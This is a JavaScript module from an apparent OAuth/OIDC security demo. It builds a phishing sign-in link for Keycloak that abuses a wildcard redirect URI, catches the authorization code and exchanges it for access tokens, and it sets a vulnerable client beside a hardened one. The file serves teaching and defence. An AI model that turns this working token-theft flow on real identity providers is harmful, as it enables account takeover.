import * as oidc from 'openid-client';
import { steal } from '../evil.js';

// Attack 4: wildcard redirect URI. The vulnerable client accepts any path
// under the app (".../*"), so an attacker can craft a sign-in link whose
// redirect_uri points at a page they control on the same site, such as a
// user-generated page or an open redirect. The code lands there, and since
// the client is public with no PKCE, the attacker swaps it for tokens.

export const menu = `
    <h2>Attack 4: phishing link with a different redirect URI (wildcard redirect)</h2>
    <p>The victim clicks a real Keycloak link. Only the <code>redirect_uri</code> has been changed.</p>
    <ul>
      <li><a href="/evil/phish?client=vulnerable">Click the phishing link (vulnerable client)</a></li>
      <li><a href="/evil/phish?client=hardened">Click the phishing link (hardened client)</a></li>
    </ul>`;

export function register(app, { clients, page, escapeHtml, APP_BASE_URL, OIDC_CLIENT_ID }) {
  const catchUri = `${APP_BASE_URL}/evil/catch`;

  // Builds the link an attacker would send in an email or chat message.
  app.get('/evil/phish', (req, res) => {
    const hardened = req.query.client === 'hardened';
    const meta = clients.vulnerable.config.serverMetadata();
    const url = new URL(meta.authorization_endpoint);
    url.search = new URLSearchParams({
      client_id: hardened ? OIDC_CLIENT_ID : clients.vulnerable.clientId,
      response_type: 'code',
      redirect_uri: catchUri,
      scope: 'openid profile email',
      state: oidc.randomState(),
    }).toString();
    res.redirect(url.href);
  });

  // The attacker's page. It receives the code and redeems it straight away.
  app.get('/evil/catch', async (req, res) => {
    const code = String(req.query.code ?? '');
    if (!code) {
      return res.send(page('Attacker page', `<p>No code arrived.</p><pre>${escapeHtml(req.originalUrl)}</pre>`));
    }
    const tokenEndpoint = clients.vulnerable.config.serverMetadata().token_endpoint;
    const r = await fetch(tokenEndpoint, {
      method: 'POST',
      body: new URLSearchParams({
        grant_type: 'authorization_code',
        code,
        client_id: clients.vulnerable.clientId,
        redirect_uri: catchUri,
      }),
    });
    const json = await r.json().catch(() => ({}));
    if (r.ok && json.access_token) steal('code sent to the attacker by a wildcard redirect URI', json.access_token);
    res.send(
      page(
        'Thanks for signing in!',
        `<p>(This looks harmless to the victim.)</p>
         <p>${r.ok ? 'The attacker now has your tokens.' : 'The attacker got a code but could not redeem it.'}
         <a href="/evil/loot">Attacker's loot page</a></p>`,
      ),
    );
  });
}
